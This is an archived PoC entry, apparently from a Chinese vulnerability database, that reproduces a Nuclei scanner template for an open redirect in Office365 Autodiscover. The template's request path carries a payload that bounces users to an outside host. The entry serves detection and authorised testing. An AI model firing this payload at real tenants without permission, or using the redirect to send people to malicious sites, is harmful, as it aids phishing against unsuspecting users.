---
title: 'office365-open-redirect: Office365 Autodiscover - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: office365-open-redirect
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/office365-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/-I8kYe-xVQwWWB0NZz-MY6cSLwPmt3FWjbe1uLjG3Aie9PU4jx4rXJ-J267Z7ASox4AW-IdDGSBUNB3ryCeV_AkXS7NHaChyphk8
references:
- https://medium.com/@heinjame/office365-open-redirect-from-autodiscover-64284d26c168
- https://s4e.io/tools/office365-autodiscover-open-redirect-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/office365-open-redirect.yaml
- https://www.silentpush.com/blog/open-redirect-vulnerability-abused-in-o365-phishing-campaigns-led-from-legitimate-domains/
---

# office365-open-redirect: Office365 Autodiscover - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-I8kYe-xVQwWWB0NZz-MY6cSLwPmt3FWjbe1uLjG3Aie9PU4jx4rXJ-J267Z7ASox4AW-IdDGSBUNB3ryCeV_AkXS7NHaChyphk8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：office365-open-redirect
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Office365 Autodiscover contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: office365-open-redirect

info:
  name: Office365 Autodiscover - Open Redirect
  author: dhiyaneshDk
  severity: medium
  description: Office365 Autodiscover contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: See the workaround detailed in the Medium post in the references.
  reference:
    - https://medium.com/@heinjame/office365-open-redirect-from-autodiscover-64284d26c168
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,office365,microsoft,misconfig,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/autodiscover/autodiscover.json/v1.0/{{randstr}}@interact.sh?Protocol=Autodiscoverv1"

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "autodiscover.interact.sh"

      - type: status
        status:
          - 302
# digest: 490a0046304402201bf711ad67420018d0dc9a15297073dd2f5dda11619eecea32f844d16f709af202207d47b5f66723e88bfb48c4f180e23e5e7a50364efa7a4f03b5e8d77908b0c29c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_office365-open-redirect-office365-autodiscover-open-redirect.yaml`](../../pocs/2025/2025_office365-open-redirect-office365-autodiscover-open-redirect.yaml)


## 参考链接

- https://medium.com/@heinjame/office365-open-redirect-from-autodiscover-64284d26c168
- https://s4e.io/tools/office365-autodiscover-open-redirect-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/office365-open-redirect.yaml
- https://www.silentpush.com/blog/open-redirect-vulnerability-abused-in-o365-phishing-campaigns-led-from-legitimate-domains/
